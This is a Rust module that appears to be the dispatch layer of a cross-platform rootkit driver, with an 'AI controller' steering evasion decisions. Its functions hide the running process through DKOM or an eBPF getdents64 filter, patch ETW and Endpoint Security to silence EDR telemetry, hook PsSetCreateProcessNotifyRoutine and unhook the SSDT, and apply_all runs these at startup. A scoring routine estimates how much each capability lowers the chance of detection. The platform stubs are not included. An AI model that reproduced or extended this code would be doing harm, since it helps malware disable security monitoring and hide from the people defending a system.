//! Kernel Driver Module — unified API for Windows KMDF, Linux eBPF, and macOS IOKit/DriverKit
//!
//! This is the single entry point the AI controller and ZTL-Max use to interact
//! with the kernel driver regardless of platform.
//!
//! ## Architecture
//! ```text
//! AIController / ZTL-Max
//!      ↓ KernelDriver::send() / hide_process()
//! driver/mod.rs  ← this file — platform dispatch
//!      ↓
//! Windows: kmdf_stub  → DeviceIoControl    → \\.\ZtlDriver (KMDF)
//! Linux:   ebpf_stub  → BPF map IPC        → eBPF program (kprobes)
//! macOS:   macos_stub → IOConnectCallMethod → ZtlDriver.dext (DriverKit)
//! ```
//!
//! ## ARM64 Note
//! All three platform stubs work natively on aarch64:
//! - Windows ARM: WOW64 + KMDF IOCTL path is unchanged
//! - Linux ARM:   eBPF BPF syscalls work on aarch64 kernels (>= 4.4)
//! - macOS ARM:   Mach/IOKit traps are identical on Apple Silicon
//! Architecture-specific code lives in `stealth/indirect_syscall.rs`.
//!
//! ## Capability-Based Decisions
//! The AI controller calls `query_capabilities()` at startup. If the driver
//! reports `dkom_available`, evasion modules that benefit from process hiding
//! get a permanent score boost (lower detection probability).
//!
//! ## Capability-Based Decisions
//! The AI controller calls `query_capabilities()` at startup. If the driver
//! reports `dkom_available`, evasion modules that benefit from process hiding
//! get a permanent score boost (lower detection probability).

pub mod ipc;

#[cfg(all(target_os = "windows", feature = "kernel-driver"))]
pub mod kmdf_stub;

#[cfg(all(target_os = "linux", feature = "kernel-driver"))]
pub mod ebpf_stub;

#[cfg(all(target_os = "macos", feature = "kernel-driver"))]
pub mod macos_stub;

use ipc::{KernelMsg, caps};

/// Full driver capability report.
/// Returned to the AI controller so it can weight decisions accordingly.
#[derive(Debug, Clone, Default)]
pub struct DriverCapabilities {
    /// Driver is loaded and responding to IPC.
    pub loaded: bool,
    /// Kernel ETW provider patching available (disable EDR telemetry).
    pub etw_patch_available: bool,
    /// DKOM (Direct Kernel Object Manipulation) — hide processes from list.
    pub dkom_available: bool,
    /// eBPF program attached (Linux: kprobes, tracepoints active).
    pub ebpf_attached: bool,
    /// EDR callback intercept (hook PsSetCreateProcessNotifyRoutine etc.).
    pub edr_intercept: bool,
    /// Syscall unhooking (restore clean SSDT entries over EDR hooks).
    pub syscall_unhook: bool,
}

impl DriverCapabilities {
    /// Score adjustment for AI: how much does having the driver reduce
    /// detection probability? Used to re-weight GBDT scores at runtime.
    /// Returns a factor in [0.0, 0.5] — subtract from raw detection prob.
    pub fn detection_reduction(&self) -> f32 {
        if !self.loaded { return 0.0; }
        let mut reduction = 0.0f32;
        if self.etw_patch_available { reduction += 0.12; }  // ETW is a major detection channel
        if self.dkom_available      { reduction += 0.15; }  // process hiding is strong
        if self.edr_intercept       { reduction += 0.20; }  // intercepting EDR callbacks
        if self.syscall_unhook      { reduction += 0.10; }  // removes ring-3 hooks
        if self.ebpf_attached       { reduction += 0.08; }  // kernel visibility into syscalls
        reduction.min(0.50)  // cap at 50% reduction
    }
}

/// High-level kernel driver interface.
/// Create once at startup via `KernelDriver::init()`.
pub struct KernelDriver {
    pub caps: DriverCapabilities,
}

impl KernelDriver {
    /// Initialize: query driver capabilities. Never panics.
    pub fn init() -> Self {
        let caps = query_capabilities();
        if caps.loaded {
            log::info!(
                "[kernel-driver] loaded — etw={} dkom={} edr_intercept={} unhook={} ebpf={}",
                caps.etw_patch_available, caps.dkom_available,
                caps.edr_intercept, caps.syscall_unhook, caps.ebpf_attached
            );
        } else {
            log::debug!("[kernel-driver] not loaded — userland fallback active");
        }
        Self { caps }
    }

    /// Hide the current process from the process list.
    /// Uses DKOM on Windows, eBPF getdents64 filter on Linux.
    pub fn hide_self(&self) -> bool {
        if !self.caps.loaded { return false; }
        let pid = std::process::id();
        self.hide_process(pid)
    }

    /// Hide any process by PID.
    pub fn hide_process(&self, pid: u32) -> bool {
        if !self.caps.loaded { return false; }
        #[cfg(all(target_os = "windows", feature = "kernel-driver"))]
        { return kmdf_stub::hide_process(pid); }
        #[cfg(all(target_os = "linux", feature = "kernel-driver"))]
        { return ebpf_stub::hide_process(pid); }
        #[cfg(all(target_os = "macos", feature = "kernel-driver"))]
        { return macos_stub::hide_process(pid); }
        #[allow(unreachable_code)]
        false
    }

    /// Disable EDR ETW providers / ESF subscriptions (suppress kernel telemetry).
    /// On macOS: patches Endpoint Security Framework audit events for this process.
    pub fn patch_etw(&self, edr_vendor: u8) -> bool {
        if !self.caps.etw_patch_available { return false; }
        #[cfg(all(target_os = "windows", feature = "kernel-driver"))]
        { return kmdf_stub::patch_etw(edr_vendor); }
        #[cfg(all(target_os = "macos", feature = "kernel-driver"))]
        { return macos_stub::patch_etw(edr_vendor); }
        #[allow(unreachable_code)]
        false
    }

    /// Register intercept on EDR process/thread notify callbacks.
    /// On Windows: hooks PsSetCreateProcessNotifyRoutine.
    /// On macOS: unregisters competing EDR ESF client subscriptions.
    pub fn intercept_edr(&self, edr_vendor: u8) -> bool {
        if !self.caps.edr_intercept { return false; }
        #[cfg(all(target_os = "windows", feature = "kernel-driver"))]
        { return kmdf_stub::intercept_edr_callback(edr_vendor); }
        #[cfg(all(target_os = "macos", feature = "kernel-driver"))]
        { return macos_stub::intercept_edr_callback(edr_vendor); }
        #[allow(unreachable_code)]
        false
    }

    /// Apply all available driver protections for a given EDR vendor.
    /// Call this once at startup when the driver is available.
    /// Returns the number of protections successfully applied.
    pub fn apply_all(&self, edr_vendor: u8) -> u32 {
        let mut applied = 0u32;
        if self.hide_self()            { applied += 1; log::info!("[kernel-driver] ✓ process hidden"); }
        if self.patch_etw(edr_vendor)  { applied += 1; log::info!("[kernel-driver] ✓ ETW patched"); }
        if self.intercept_edr(edr_vendor) { applied += 1; log::info!("[kernel-driver] ✓ EDR intercept active"); }
        applied
    }
}

/// Query the driver status. Returns default (all false) when not compiled in
/// or when the driver failed to load.
pub fn query_capabilities() -> DriverCapabilities {
    #[cfg(all(target_os = "windows", feature = "kernel-driver"))]
    { return kmdf_stub::query(); }
    #[cfg(all(target_os = "linux", feature = "kernel-driver"))]
    { return ebpf_stub::query(); }
    #[cfg(all(target_os = "macos", feature = "kernel-driver"))]
    { return macos_stub::query(); }
    #[allow(unreachable_code)]
    DriverCapabilities::default()
}
